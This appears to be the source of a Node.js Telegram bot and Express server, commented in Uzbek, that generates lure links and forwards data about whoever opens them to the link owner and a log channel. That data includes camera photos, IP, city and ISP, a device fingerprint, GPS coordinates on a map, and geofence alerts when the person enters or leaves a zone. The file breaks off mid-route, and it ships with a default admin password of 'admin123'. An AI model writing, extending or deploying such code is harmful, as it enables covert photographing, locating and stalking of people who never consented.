require('dotenv').config();
const express = require('express');
const multer = require('multer');
const { Telegraf, Markup } = require('telegraf');
const axios = require('axios');
const FormData = require('form-data');
const path = require('path');
const fs = require('fs');
const { v4: uuidv4 } = require('uuid');

if (!process.env.BOT_TOKEN) {
  console.error('❌ BOT_TOKEN kiritilmagan!');
  process.exit(1);
}

const publicDir = path.join(__dirname, 'public');
const uploadDir = path.join(__dirname, 'uploads');
const dbFile = path.join(__dirname, 'data.json');
[publicDir, uploadDir].forEach(d => { if (!fs.existsSync(d)) fs.mkdirSync(d, { recursive: true }); });

const SUPER_ADMIN_ID = String(process.env.SUPER_ADMIN_ID || '').trim();
const ADMIN_IDS = String(process.env.ADMIN_CHAT_ID || SUPER_ADMIN_ID)
  .split(',').map(s => s.trim()).filter(Boolean);
const ADMIN_PASS = process.env.ADMIN_PASS || 'admin123';
const PORT = Number(process.env.PORT) || 3000;
const HOST_URL = (process.env.HOST_URL || process.env.RENDER_EXTERNAL_URL || `http://localhost:${PORT}`).replace(/\/$/, '');

const app = express();
app.set('trust proxy', true);
app.use(express.json({ limit: '30mb' }));
app.use(express.static(publicDir));

const bot = new Telegraf(process.env.BOT_TOKEN);
bot.catch((err, ctx) => { console.error('Bot xatosi:', err.message); });

// ================== BAZA ==================
let db = { users: {}, links: {}, geofences: {}, reports: [], settings: { logChannel: '' } };
const FALLBACK_OWNER = SUPER_ADMIN_ID || ADMIN_IDS[0] || '';

if (fs.existsSync(dbFile)) {
  try {
    const p = JSON.parse(fs.readFileSync(dbFile, 'utf8'));
    db.users = p.users || {};
    db.links = p.links || {};
    db.geofences = p.geofences || {};
    db.reports = Array.isArray(p.reports) ? p.reports : [];
    db.settings = p.settings || { logChannel: '' };
    delete db.users['👥 Foydalanuvchilar'];
    for (const [id, l] of Object.entries(db.links)) {
      if (!l.id) l.id = id;
      if (!l.ownerId) l.ownerId = FALLBACK_OWNER;
      if (l.active === undefined) l.active = true;
      if (l.usedCount === undefined) l.usedCount = 0;
      if (l.maxUses === undefined) l.maxUses = null;
      if (!l.openedBy) l.openedBy = {};
    }
    for (const ownerId of Object.keys(db.geofences)) {
      if (Array.isArray(db.geofences[ownerId])) {
        db.geofences[ownerId].forEach(z => { if (!z.id) z.id = uuidv4().substring(0, 6); });
      }
    }
  } catch (e) { console.error('Baza o\'qish xatosi:', e.message); }
}

let saving = false, queued = false;
function saveDb() {
  if (saving) { queued = true; return; }
  saving = true;
  if (db.reports.length > 1000) db.reports = db.reports.slice(-1000);
  const tmp = dbFile + '.tmp';
  fs.writeFile(tmp, JSON.stringify(db, null, 2), err => {
    if (err) { saving = false; return; }
    fs.rename(tmp, dbFile, () => {
      saving = false;
      if (queued) { queued = false; saveDb(); }
    });
  });
}

// ================== HOLATLAR ==================
const adminState = {};
const userStates = {};
const rateLimit = new Map();

function esc(s) {
  return String(s ?? '')
    .replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
}
function isSuperAdmin(id) { return String(id) === SUPER_ADMIN_ID; }
function isAdmin(id) { return ADMIN_IDS.includes(String(id)) || isSuperAdmin(id); }
function canUse(id) { return isAdmin(id) || db.users[String(id)]?.status === 'active'; }
function formatLimit(m) { return (m === null || m === undefined) ? '♾ Cheksiz' : `${m} marta`; }

async function getIpDetails(req) {
  const raw = (req.headers['cf-connecting-ip'] || (req.headers['x-forwarded-for'] || '').split(',')[0] || req.ip || '').replace('::ffff:', '').trim();
  if (!raw || raw === '127.0.0.1' || raw === '::1') return { ip: raw || 'Lokal', location: 'Lokal', isp: 'Lokal' };
  try {
    const r = await axios.get(`http://ip-api.com/json/${raw}?fields=status,country,city,isp,query`, { timeout: 3500 });
    if (r.data?.status === 'success') return { ip: r.data.query, location: `${r.data.country}, ${r.data.city}`, isp: r.data.isp };
  } catch (e) {}
  return { ip: raw, location: 'Noma\'lum', isp: 'Noma\'lum' };
}

function getDistance(a1, o1, a2, o2) {
  const R = 6371e3, rad = x => x * Math.PI / 180;
  const dLat = rad(a2 - a1), dLon = rad(o2 - o1);
  const a = Math.sin(dLat/2)**2 + Math.cos(rad(a1))*Math.cos(rad(a2))*Math.sin(dLon/2)**2;
  return R * 2 * Math.atan2(Math.sqrt(a), Math.sqrt(1 - a));
}

async function sendToLogChannel(text) {
  const ch = db.settings?.logChannel;
  if (!ch) return;
  bot.telegram.sendMessage(ch, text, { parse_mode: 'HTML' }).catch(() => {});
}

async function checkGeofences(ownerId, lat, lon) {
  const zones = db.geofences[ownerId];
  if (!Array.isArray(zones)) return;
  let changed = false;
  for (const z of zones) {
    const d = getDistance(lat, lon, z.lat, z.lon);
    const inside = d <= (z.radius || 200);
    if (inside && !z.inside) {
      z.inside = true; changed = true;
      const msg = `🚨 <b>GEOFENCE:</b> "${esc(z.name)}" hududiga <b>KIRDI</b> (${Math.round(d)} m)`;
      bot.telegram.sendMessage(ownerId, msg, { parse_mode: 'HTML' }).catch(() => {});
      sendToLogChannel(`🚨 Egasi <code>${ownerId}</code>: ${msg}`);
    } else if (!inside && z.inside) {
      z.inside = false; changed = true;
      const msg = `⚠️ <b>GEOFENCE:</b> "${esc(z.name)}" hududidan <b>CHIQDI</b> (${Math.round(d)} m)`;
      bot.telegram.sendMessage(ownerId, msg, { parse_mode: 'HTML' }).catch(() => {});
      sendToLogChannel(`⚠️ Egasi <code>${ownerId}</code>: ${msg}`);
    }
  }
  if (changed) saveDb();
}

// ================== MENYU ==================
const MENU = {
  INSTA: '📸 Standart Havola',
  IMAGE: '🖼 Rasm + Havola',
  TEXT: '📝 Matn + Havola',
  MY_LINKS: '🔗 Mening havolalarim',
  REPORTS: '📋 Oxirgi hisobotlar',
  USERS: '👥 Foydalanuvchilar',
  STATS: '📊 Statistika',
  ADD_USER: '➕ User qo\'shish',
  DEL_USER: '🗑 User o\'chirish',
  FIND_USER: '🔍 User qidirish',
  GEOS: '📍 Geofencelar',
  ADD_GEO: '📍 Geofence qo\'shish',
  LOG_CH: '📢 Log kanal',
  WEB_APP: '🌐 Web Ilova'
};
const MENU_SET = new Set(Object.values(MENU));

function mainMenu(userId) {
  const rows = [
    [MENU.INSTA, MENU.IMAGE],
    [MENU.TEXT, MENU.MY_LINKS],
    [MENU.REPORTS]
  ];
  if (isAdmin(userId)) rows.push([MENU.USERS, MENU.STATS]);
  if (isSuperAdmin(userId)) {
    rows.push([MENU.ADD_USER, MENU.DEL_USER]);
    rows.push([MENU.FIND_USER, MENU.GEOS]);
    rows.push([MENU.ADD_GEO, MENU.LOG_CH]);
  }
  rows.push([MENU.WEB_APP]);
  return Markup.keyboard(rows).resize();
}

function limitKeyboard() {
  return Markup.inlineKeyboard([
    [Markup.button.callback('1 marta', 'lim_1'), Markup.button.callback('2 marta', 'lim_2'), Markup.button.callback('5 marta', 'lim_5')],
    [Markup.button.callback('10 marta', 'lim_10'), Markup.button.callback('♾ Cheksiz', 'lim_inf'), Markup.button.callback('✏️ Qo\'lda', 'lim_custom')],
    [Markup.button.callback('❌ Bekor qilish', 'lim_cancel')]
  ]);
}

function createLink(ownerId, type, maxUses, extra = {}) {
  const id = uuidv4().substring(0, 8);
  db.links[id] = {
    id, type, ownerId,
    maxUses: (maxUses === null || maxUses === undefined || maxUses === 0) ? null : Number(maxUses),
    usedCount: 0, clicks: 0, active: true, openedBy: {},
    createdAt: new Date().toLocaleString('uz-UZ'), ...extra
  };
  saveDb();
  return id;
}

// ================== HISOBOT YUBORISH ==================
async function sendReportToTelegram(photoPath, data) {
  const { time, ownerId, deviceInfo, screenTime, linkId, cameraType, ipDetails, lat, lon } = data;
  const token = process.env.BOT_TOKEN;
  const url = `https://api.telegram.org/bot${token}/sendPhoto`;

  let cap = `<b>${esc(cameraType || '📸 Kamera')}</b>${linkId ? ` #link_${esc(linkId)}` : ''}\n🕒 <b>Vaqt:</b> ${esc(time || 'N/A')}`;
  const add = s => { if (cap.length + s.length < 1000) cap += s; };

  if (ownerId) add(`\n👤 Egasi: <code>${esc(ownerId)}</code>`);
  if (ipDetails) {
    add(`\n\n🌐 <b>Tarmoq:</b>`);
    add(`\n• IP: <code>${esc(ipDetails.ip)}</code>`);
    add(`\n• Manzil: <code>${esc(ipDetails.location)}</code>`);
    add(`\n• Provayder: <code>${esc(ipDetails.isp)}</code>`);
  }
  if (deviceInfo) {
    add(`\n\n📱 <b>Qurilma:</b>`);
    if (deviceInfo.fingerprint) add(`\n• ID: <code>${esc(deviceInfo.fingerprint)}</code>`);
    if (deviceInfo.model) add(`\n• Model: <code>${esc(deviceInfo.model)}</code>`);
    if (deviceInfo.os) add(`\n• OS: <code>${esc(deviceInfo.os)}</code>`);
    if (deviceInfo.browser) add(`\n• Brauzer: <code>${esc(deviceInfo.browser)}</code>`);
    if (deviceInfo.screen) add(`\n• Ekran: <code>${esc(deviceInfo.screen)}</code>`);
    if (deviceInfo.cpu) add(`\n• CPU: <code>${esc(deviceInfo.cpu)}</code>`);
    if (deviceInfo.ram) add(`\n• RAM: <code>${esc(deviceInfo.ram)}</code>`);
    if (deviceInfo.battery) add(`\n• Batareya: <code>${esc(deviceInfo.battery)}</code>`);
    if (deviceInfo.network) add(`\n• Tarmoq: <code>${esc(deviceInfo.network)}</code>`);
  }
  if (screenTime) add(`\n\n⏱ Sahifada: ${esc(screenTime)}`);
  if (lat && lon) add(`\n📍 <a href="https://maps.google.com/?q=${lat},${lon}">Xaritada ochish</a>`);

  const recipients = new Set();
  if (ownerId === SUPER_ADMIN_ID) ADMIN_IDS.forEach(id => recipients.add(id));
  else if (ownerId) recipients.add(ownerId);
  if (db.settings.logChannel) recipients.add(db.settings.logChannel);

  await Promise.all([...recipients].map(chatId => {
    const fd = new FormData();
    fd.append('chat_id', chatId);
    fd.append('photo', fs.createReadStream(photoPath));
    fd.append('caption', cap);
    fd.append('parse_mode', 'HTML');
    return axios.post(url, fd, { headers: fd.getHeaders(), timeout: 20000 })
      .catch(e => console.error(`SendPhoto ${chatId}:`, e.response?.data?.description || e.message));
  }));
}

// ================== BOT: START VA KOMANDALAR ==================
bot.start(async ctx => {
  const userId = String(ctx.from.id);
  delete adminState[userId]; delete userStates[userId];

  if (isAdmin(userId)) {
    adminState[userId] = { step: 'awaiting_password' };
    return ctx.reply('🔐 <b>Admin panel</b>\nParolni kiriting:', { parse_mode: 'HTML' });
  }

  if (!db.users[userId]) {
    db.users[userId] = {
      id: userId,
      name: ctx.from.first_name || 'Noma\'lum',
      username: ctx.from.username ? `@${ctx.from.username}` : '',
      status: 'pending',
      joinedAt: new Date().toISOString()
    };
    saveDb();
  }
  const u = db.users[userId];
  if (u.status === 'pending') {
    ctx.reply('⏳ So\'rovingiz yuborildi. Tasdiqlanishini kuting...');
    ADMIN_IDS.forEach(id => bot.telegram.sendMessage(id,
      `🆕 <b>Yangi foydalanuvchi</b>\n👤 ${esc(u.name)} ${esc(u.username)}\n🆔 <code>${userId}</code>`,
      { parse_mode: 'HTML', ...Markup.inlineKeyboard([[Markup.button.callback('✅ Tasdiqlash', `accept_${userId}`), Markup.button.callback('❌ Rad etish', `reject_${userId}`)]]) }
    ).catch(() => {}));
  } else if (u.status === 'active') {
    ctx.reply(`👋 Xush kelibsiz, <b>${esc(u.name)}</b>!`, { parse_mode: 'HTML', ...mainMenu(userId) });
  } else {
    ctx.reply('🚫 Kirishingiz cheklangan.');
  }
});

bot.command('cancel', ctx => {
  const id = String(ctx.from.id);
  delete adminState[id]; delete userStates[id];
  ctx.reply('❌ Bekor qilindi.', mainMenu(id));
});

bot.command('help', ctx => ctx.reply(
  'ℹ️ <b>Yordam</b>\n\n/start - Boshlash\n/cancel - Bekor qilish\n\nPastdagi menyudan foydalaning.',
  { parse_mode: 'HTML' }
));

// ================== INLINE CALLBACKS ==================
bot.action(/^accept_(.+)/, ctx => {
  ctx.answerCbQuery();
  if (!isAdmin(ctx.from.id)) return;
  const id = ctx.match[1];
  if (db.users[id]) {
    db.users[id].status = 'active'; saveDb();
    ctx.editMessageText(`✅ <code>${id}</code> tasdiqlandi.`, { parse_mode: 'HTML' }).catch(() => {});
    bot.telegram.sendMessage(id, '🎉 Kirish tasdiqlandi!', mainMenu(id)).catch(() => {});
  }
});

bot.action(/^reject_(.+)/, ctx => {
  ctx.answerCbQuery();
  if (!isAdmin(ctx.from.id)) return;
  const id = ctx.match[1];
  if (db.users[id]) { db.users[id].status = 'banned'; saveDb(); }
  ctx.editMessageText(`❌ <code>${id}</code> rad etildi.`, { parse_mode: 'HTML' }).catch(() => {});
});

bot.action(/^lim_(.+)$/, async ctx => {
  ctx.answerCbQuery();
  const userId = String(ctx.from.id);
  const st = userStates[userId];
  if (!st || st.step !== 'awaiting_limit') return;
  const val = ctx.match[1];
  if (val === 'cancel') { delete userStates[userId]; return ctx.editMessageText('❌ Bekor qilindi.').catch(() => {}); }
  if (val === 'custom') {
    userStates[userId] = { ...st, step: 'awaiting_custom_limit' };
    return ctx.editMessageText('✏️ Havola necha marta ochilsin? Faqat raqam kiriting:').catch(() => {});
  }
  const max = val === 'inf' ? null : parseInt(val, 10);
  await ctx.editMessageText(`✅ Limit: <b>${formatLimit(max)}</b>`, { parse_mode: 'HTML' }).catch(() => {});
  await proceedAfterLimit(ctx, userId, st.linkType, max);
});

async function proceedAfterLimit(ctx, userId, linkType, maxUses) {
  if (linkType === 'insta') {
    const id = createLink(userId, 'insta', maxUses);
    return ctx.reply(`✅ <b>Havola tayyor!</b>\n\n🔗 <code>${HOST_URL}/v/${id}</code>\n🎯 ${formatLimit(maxUses)}`,
      { parse_mode: 'HTML', ...mainMenu(userId) });
  }
  if (linkType === 'image') {
    userStates[userId] = { step: 'awaiting_image', maxUses };
    return ctx.reply('🖼 Rasmni yuboring:', mainMenu(userId));
  }
  if (linkType === 'text') {
    userStates[userId] = { step: 'awaiting_text', maxUses };
    return ctx.reply('📝 Matnni yuboring:', mainMenu(userId));
  }
}

bot.action(/^linkinfo_(.+)/, ctx => {
  ctx.answerCbQuery();
  const id = ctx.match[1], l = db.links[id];
  if (!l) return;
  const userId = String(ctx.from.id);
  if (l.ownerId !== userId && !isAdmin(userId)) return;
  const reps = db.reports.filter(r => r.linkId === id);
  const msg =
    `<b>🔗 Havola:</b> <code>${id}</code>\n` +
    `Turi: <b>${l.type}</b>\nHolat: ${l.active === false ? '⏸' : '🟢'}\n` +
    `Limit: <b>${formatLimit(l.maxUses)}</b>\nIshlatilgan: <b>${l.usedCount || 0}</b>\n` +
    `Kirishlar: <b>${l.clicks || 0}</b>\nQaydlar: <b>${reps.length}</b>`;
  ctx.reply(msg, {
    parse_mode: 'HTML',
    ...Markup.inlineKeyboard([
      [Markup.button.callback(l.active === false ? '▶️ Yoqish' : '⏸ To\'xtatish', `linktoggle_${id}`)],
      [Markup.button.callback('🗑 O\'chirish', `dellink_${id}`)]
    ])
  });
});

bot.action(/^linktoggle_(.+)/, ctx => {
  ctx.answerCbQuery();
  const id = ctx.match[1], l = db.links[id];
  if (!l) return;
  const userId = String(ctx.from.id);
  if (l.ownerId !== userId && !isAdmin(userId)) return;
  l.active = !(l.active !== false);
  saveDb();
  ctx.reply(l.active ? `✅ <code>${id}</code> yoqildi.` : `⏸ <code>${id}</code> to'xtatildi.`, { parse_mode: 'HTML' });
});

bot.action(/^dellink_(.+)/, ctx => {
  ctx.answerCbQuery('O\'chirildi');
  const id = ctx.match[1], l = db.links[id];
  if (!l) return;
  const userId = String(ctx.from.id);
  if (l.ownerId !== userId && !isSuperAdmin(userId)) return;
  if (l.imageUrl) {
    const p = path.join(publicDir, l.imageUrl);
    if (fs.existsSync(p)) fs.unlinkSync(p);
  }
  delete db.links[id]; saveDb();
  ctx.editMessageText(`🗑 <code>${id}</code> o'chirildi.`, { parse_mode: 'HTML' }).catch(() => {});
});

bot.action(/^uinfo_(.+)/, ctx => {
  ctx.answerCbQuery();
  if (!isSuperAdmin(ctx.from.id)) return;
  const id = ctx.match[1], u = db.users[id];
  if (!u) return ctx.reply('Topilmadi.');
  const links = Object.values(db.links).filter(l => l.ownerId === id).length;
  const reps = db.reports.filter(r => r.userId === id).length;
  const btns = [];
  if (u.status === 'pending') btns.push([Markup.button.callback('✅ Tasdiqlash', `accept_${id}`), Markup.button.callback('❌ Rad etish', `reject_${id}`)]);
  if (u.status === 'active') btns.push([Markup.button.callback('🚫 Bloklash', `userban_${id}`)]);
  if (u.status === 'banned') btns.push([Markup.button.callback('✅ Blokdan chiqarish', `userunban_${id}`)]);
  btns.push([Markup.button.callback('🗑 O\'chirish', `userdel_${id}`)]);
  ctx.reply(
    `👤 <b>Foydalanuvchi</b>\n🆔 <code>${id}</code>\n👤 ${esc(u.name || 'N/A')}\n📛 ${esc(u.username || '—')}\n📌 ${u.status}\n🔗 ${links} | 📋 ${reps}`,
    { parse_mode: 'HTML', ...Markup.inlineKeyboard(btns) }
  );
});

bot.action(/^userban_(.+)/, ctx => {
  ctx.answerCbQuery('Bloklandi');
  if (!isSuperAdmin(ctx.from.id)) return;
  const id = ctx.match[1];
  if (db.users[id]) { db.users[id].status = 'banned'; saveDb(); ctx.editMessageText(`🚫 <code>${id}</code> bloklandi.`, { parse_mode: 'HTML' }).catch(() => {}); }
});
bot.action(/^userunban_(.+)/, ctx => {
  ctx.answerCbQuery('Faollashtirildi');
  if (!isSuperAdmin(ctx.from.id)) return;
  const id = ctx.match[1];
  if (db.users[id]) { db.users[id].status = 'active'; saveDb(); ctx.editMessageText(`✅ <code>${id}</code> faollashtirildi.`, { parse_mode: 'HTML' }).catch(() => {}); }
});
bot.action(/^userdel_(.+)/, ctx => {
  ctx.answerCbQuery('O\'chirildi');
  if (!isSuperAdmin(ctx.from.id)) return;
  const id = ctx.match[1];
  if (db.users[id]) { delete db.users[id]; saveDb(); ctx.editMessageText(`🗑 <code>${id}</code> o'chirildi.`, { parse_mode: 'HTML' }).catch(() => {}); }
});

bot.action(/^geodel_(\d+)_([a-z0-9]+)$/i, ctx => {
  ctx.answerCbQuery('O\'chirildi');
  if (!isSuperAdmin(ctx.from.id)) return;
  const [, owner, gid] = ctx.match;
  if (db.geofences[owner]) {
    db.geofences[owner] = db.geofences[owner].filter(z => (z.id || 'x') !== gid);
    saveDb();
    ctx.editMessageText('🗑 Geofence o\'chirildi.', { parse_mode: 'HTML' }).catch(() => {});
  }
});

bot.action('admin_clear_reports', ctx => {
  ctx.answerCbQuery('Tozalandi');
  if (!isSuperAdmin(ctx.from.id)) return;
  db.reports = []; saveDb();
  ctx.reply('🧹 Hisobotlar tozalandi.');
});

// ================== TEXT HANDLER ==================
bot.on('text', async ctx => {
  const userId = String(ctx.from.id);
  const text = ctx.message.text.trim();

  // Admin parol
  if (isAdmin(userId) && adminState[userId]?.step === 'awaiting_password') {
    if (text === ADMIN_PASS) {
      adminState[userId] = { step: 'idle' };
      return ctx.reply('✅ <b>Xush kelibsiz, Admin!</b>', { parse_mode: 'HTML', ...mainMenu(userId) });
    }
    return ctx.reply('❌ Parol xato!');
  }

  // Admin holatlari
  if (isAdmin(userId)) {
    const st = adminState[userId] || userStates[userId];
    if (st?.step === 'awaiting_new_user_id') {
      if (!/^\d+$/.test(text)) return ctx.reply('⚠️ ID raqamlardan iborat bo\'lsin.');
      db.users[text] = { id: text, name: 'Admin qo\'shgan', status: 'active', joinedAt: new Date().toISOString() };
      saveDb(); adminState[userId] = { step: 'idle' };
      return ctx.reply(`✅ <code>${text}</code> qo'shildi.`, { parse_mode: 'HTML', ...mainMenu(userId) });
    }
    if (st?.step === 'awaiting_delete_id') {
      if (db.users[text]) { delete db.users[text]; saveDb(); ctx.reply(`🗑 <code>${text}</code> o'chirildi.`, { parse_mode: 'HTML', ...mainMenu(userId) }); }
      else ctx.reply('⚠️ Topilmadi.');
      adminState[userId] = { step: 'idle' }; return;
    }
    if (st?.step === 'awaiting_find_user') {
      adminState[userId] = { step: 'idle' };
      const u = db.users[text];
      if (!u) return ctx.reply('⚠️ Topilmadi.');
      return ctx.reply(`👤 <b>${esc(u.name)}</b> (<code>${text}</code>) — ${u.status}`, { parse_mode: 'HTML' });
    }
    if (st?.step === 'awaiting_geo_user') {
      adminState[userId] = { ...st, step: 'awaiting_geo_name', targetId: text };
      return ctx.reply('🏷 Hudud nomini kiriting:');
    }
    if (st?.step === 'awaiting_geo_name') {
      adminState[userId] = { ...st, step: 'awaiting_geo_coords', geoName: text };
      return ctx.reply('🌐 Koordinatalarni <code>lat, lon</code> ko\'rinishida yuboring:', { parse_mode: 'HTML' });
    }
    if (st?.step === 'awaiting_geo_coords') {
      const [lat, lon] = text.split(',').map(s => parseFloat(s.trim()));
      if (!isNaN(lat) && !isNaN(lon)) {
        if (!db.geofences[st.targetId]) db.geofences[st.targetId] = [];
        db.geofences[st.targetId].push({ id: uuidv4().substring(0, 6), name: st.geoName, lat, lon, radius: 200, inside: false });
        saveDb(); adminState[userId] = { step: 'idle' };
        return ctx.reply(`✅ Geofence "${esc(st.geoName)}" o'rnatildi!`, { parse_mode: 'HTML', ...mainMenu(userId) });
      }
      return ctx.reply('❌ Format: <code>40.7238, 72.7564</code>', { parse_mode: 'HTML' });
    }
    if (st?.step === 'awaiting_log_channel') {
      const ch = text.trim(); adminState[userId] = { step: 'idle' };
      if (!ch.startsWith('@') && !ch.startsWith('-100')) return ctx.reply('⚠️ @kanal yoki -100... kiriting.');
      try {
        await bot.telegram.sendMessage(ch, '✅ <b>Log kanal ulandi!</b>', { parse_mode: 'HTML' });
        db.settings.logChannel = ch; saveDb();
        return ctx.reply(`✅ Log kanal: <code>${esc(ch)}</code>`, { parse_mode: 'HTML', ...mainMenu(userId) });
      } catch (e) {
        return ctx.reply(`❌ Xato: <code>${esc(e.message)}</code>\nBotni kanalga admin qiling!`, { parse_mode: 'HTML' });
      }
    }
  }

  // Menyu tugmalari
  if (MENU_SET.has(text)) {
    delete adminState[userId]; delete userStates[userId];
    if (!canUse(userId)) return ctx.reply('🚫 Ruxsat yo\'q.');

    switch (text) {
      case MENU.INSTA:
        userStates[userId] = { step: 'awaiting_limit', linkType: 'insta' };
        return ctx.reply('🎯 Limitni tanlang:', limitKeyboard());
      case MENU.IMAGE:
        userStates[userId] = { step: 'awaiting_limit', linkType: 'image' };
        return ctx.reply('🎯 Limitni tanlang:', limitKeyboard());
      case MENU.TEXT:
        userStates[userId] = { step: 'awaiting_limit', linkType: 'text' };
        return ctx.reply('🎯 Limitni tanlang:', limitKeyboard());
      case MENU.MY_LINKS: {
        const my = Object.values(db.links).filter(l => l.ownerId === userId);
        if (!my.length) return ctx.reply('📭 Havolalar yo\'q.');
        let msg = '🔗 <b>Havolalaringiz:</b>\n\n';
        const inline = [];
        my.slice(-10).forEach((l, i) => {
          msg += `${i + 1}. <b>${l.type}</b> | ${l.usedCount || 0}/${l.maxUses ?? '∞'}\n<code>${HOST_URL}/v/${l.id}</code>\n\n`;
          inline.push([Markup.button.callback(`📊 Tahlil (${l.id})`, `linkinfo_${l.id}`), Markup.button.callback('🗑', `dellink_${l.id}`)]);
        });
        return ctx.reply(msg, { parse_mode: 'HTML', ...Markup.inlineKeyboard(inline) });
      }
      case MENU.REPORTS: {
        let reps = db.reports;
        if (!isSuperAdmin(userId)) reps = reps.filter(r => r.userId === userId);
        reps = reps.slice(-8).reverse();
        if (!reps.length) return ctx.reply('📭 Hisobotlar yo\'q.');
        let msg = '📋 <b>Oxirgi hisobotlar:</b>\n\n';
        reps.forEach((r, i) => {
          msg += `<b>${i + 1}.</b> 🕒 ${esc(r.time || 'N/A')}\n`;
          if (r.linkId) msg += `🔗 <code>${esc(r.linkId)}</code>\n`;
          if (r.ip) msg += `🌐 <code>${esc(r.ip)}</code>\n`;
          if (r.lat && r.lon) msg += `📍 <a href="https://maps.google.com/?q=${r.lat},${r.lon}">Xarita</a>\n`;
          msg += '────────────\n';
        });
        return ctx.reply(msg, { parse_mode: 'HTML', disable_web_page_preview: true });
      }
      case MENU.USERS: {
        if (!isAdmin(userId)) return;
        const users = Object.values(db.users);
        if (!users.length) return ctx.reply('Foydalanuvchilar yo\'q.');
        let list = `👥 <b>Foydalanuvchilar (${users.length}):</b>\n\n`;
        const btns = [];
        users.forEach((u, i) => {
          const icon = u.status === 'active' ? '✅' : u.status === 'pending' ? '⏳' : '🚫';
          list += `${i + 1}. ${icon} <b>${esc(u.name)}</b> (<code>${u.id}</code>)\n`;
          if (isSuperAdmin(userId)) btns.push([Markup.button.callback(`${icon} ${u.name} (${u.id})`, `uinfo_${u.id}`)]);
        });
        return ctx.reply(list, { parse_mode: 'HTML', ...(btns.length ? Markup.inlineKeyboard(btns) : {}) });
      }
      case MENU.STATS:
        if (!isAdmin(userId)) return;
        return ctx.reply(
          `📊 <b>Statistika</b>\n\n🌐 <code>${HOST_URL}</code>\n📢 Log: <code>${esc(db.settings.logChannel || 'Yo\'q')}</code>\n👥 Users: <b>${Object.keys(db.users).length}</b>\n🔗 Links: <b>${Object.keys(db.links).length}</b>\n📸 Reports: <b>${db.reports.length}</b>`,
          { parse_mode: 'HTML' }
        );
      case MENU.ADD_USER:
        if (!isSuperAdmin(userId)) return;
        adminState[userId] = { step: 'awaiting_new_user_id' };
        return ctx.reply('➕ ID kiriting:');
      case MENU.DEL_USER:
        if (!isSuperAdmin(userId)) return;
        adminState[userId] = { step: 'awaiting_delete_id' };
        return ctx.reply('🗑 ID kiriting:');
      case MENU.FIND_USER:
        if (!isSuperAdmin(userId)) return;
        adminState[userId] = { step: 'awaiting_find_user' };
        return ctx.reply('🔍 ID kiriting:');
      case MENU.GEOS: {
        if (!isSuperAdmin(userId)) return;
        let msg = '📍 <b>Geofencelar:</b>\n\n', count = 0;
        const btns = [];
        Object.entries(db.geofences).forEach(([owner, arr]) => {
          if (!Array.isArray(arr)) return;
          arr.forEach(z => {
            count++;
            msg += `👤 <code>${owner}</code> — <b>${esc(z.name)}</b> (${z.lat.toFixed(4)}, ${z.lon.toFixed(4)})\n`;
            btns.push([Markup.button.callback(`🗑 ${z.name}`, `geodel_${owner}_${z.id || 'x'}`)]);
          });
        });
        if (!count) return ctx.reply('Geofencelar yo\'q.');
        return ctx.reply(msg, { parse_mode: 'HTML', ...Markup.inlineKeyboard(btns) });
      }
      case MENU.ADD_GEO:
        if (!isSuperAdmin(userId)) return;
        adminState[userId] = { step: 'awaiting_geo_user' };
        return ctx.reply('📍 Qaysi foydalanuvchi ID siga?');
      case MENU.LOG_CH:
        if (!isSuperAdmin(userId)) return;
        adminState[userId] = { step: 'awaiting_log_channel' };
        return ctx.reply('📢 Kanal ID yoki @username kiriting.\n⚠️ Botni kanalga <b>Admin</b> qiling!', { parse_mode: 'HTML' });
      case MENU.WEB_APP:
        return ctx.reply('🌐 Web Ilova:', Markup.inlineKeyboard([[Markup.button.webApp('🚀 Ochish', HOST_URL)]]));
    }
    return;
  }

  // Foydalanuvchi holatlari
  const st = userStates[userId] || adminState[userId];
  if (st?.step === 'awaiting_custom_limit') {
    const n = parseInt(text, 10);
    if (isNaN(n) || n <= 0) return ctx.reply('⚠️ Musbat son kiriting:');
    delete userStates[userId]; delete adminState[userId];
    return proceedAfterLimit(ctx, userId, st.linkType, n);
  }
  if (st?.step === 'awaiting_text' && canUse(userId)) {
    const maxUses = st.maxUses ?? null;
    const id = createLink(userId, 'text', maxUses, { content: text });
    userStates[userId] = { step: 'idle' }; adminState[userId] = { step: 'idle' };
    return ctx.reply(`✅ <b>Havola tayyor!</b>\n\n🔗 <code>${HOST_URL}/v/${id}</code>\n🎯 ${formatLimit(maxUses)}`,
      { parse_mode: 'HTML', ...mainMenu(userId) });
  }
});

// ================== PHOTO HANDLER (link yaratish) ==================
bot.on('photo', async ctx => {
  const userId = String(ctx.from.id);
  const st = userStates[userId];
  if (st?.step !== 'awaiting_image' || !canUse(userId)) return;
  try {
    const photo = ctx.message.photo[ctx.message.photo.length - 1];
    const fileLink = await bot.telegram.getFileLink(photo.file_id);
    const resp = await axios({ url: fileLink.href, responseType: 'stream' });
    const fileName = `media_${uuidv4().substring(0, 8)}.jpg`;
    const filePath = path.join(publicDir, fileName);
    const writer = fs.createWriteStream(filePath);
    resp.data.pipe(writer);
    writer.on('finish', () => {
      const maxUses = st.maxUses ?? null;
      const id = createLink(userId, 'image', maxUses, { imageUrl: `/${fileName}` });
      userStates[userId] = { step: 'idle' }; adminState[userId] = { step: 'idle' };
      ctx.reply(`✅ <b>Havola tayyor!</b>\n\n🔗 <code>${HOST_URL}/v/${id}</code>\n🎯 ${formatLimit(maxUses)}`,
        { parse_mode: 'HTML', ...mainMenu(userId) });
    });
    writer.on('error', () => ctx.reply('❌ Rasm saqlashda xato.'));
  } catch (e) {
    ctx.reply('❌ Rasm yuklashda xato.');
  }
});

// ================== EXPRESS ROUTES ==================
const upload = multer({ dest: uploadDir, limits: { fileSize: 25 * 1024 * 1024 } });

app.get('/health', (req, res) => res.status(200).send('OK'));
app.get('/', (req, res) => res.sendFile(path.join(publicDir, 'index.html')));
app.get('/v/:id', (req, res) => res.sendFile(path.join(publicDir, 'index.html')));

app.get('/api/link/:id', async (req, res) => {
  try {
    const link = db.links[req.params.id];
    if (!link) return res.status(404).json({ error: 'Havola topilmadi' });
    if (link.active === false) return res.status(403).json({ error: 'To\'xtatilgan' });

    const max = link.maxUses;
    const used = link.usedCount || 0;
    if (max !== null && max !== undefined && used >= max) {
      return res.status(403).json({ error: 'Limit tugagan', limitReached: true });
    }

    link.usedCount = used + 1;
    link.clicks = (link.clicks || 0) + 1;

    const ip = ((req.headers['cf-connecting-ip'] || (req.headers['x-forwarded-for'] || '').split(',')[0] || req.ip || '')).replace('::ffff:', '').trim();
    const ua = req.headers['user-agent'] || '';
    const fpKey = Buffer.from(ua + '|' + ip).toString('base64').substring(0, 24);
    if (!link.openedBy) link.openedBy = {};
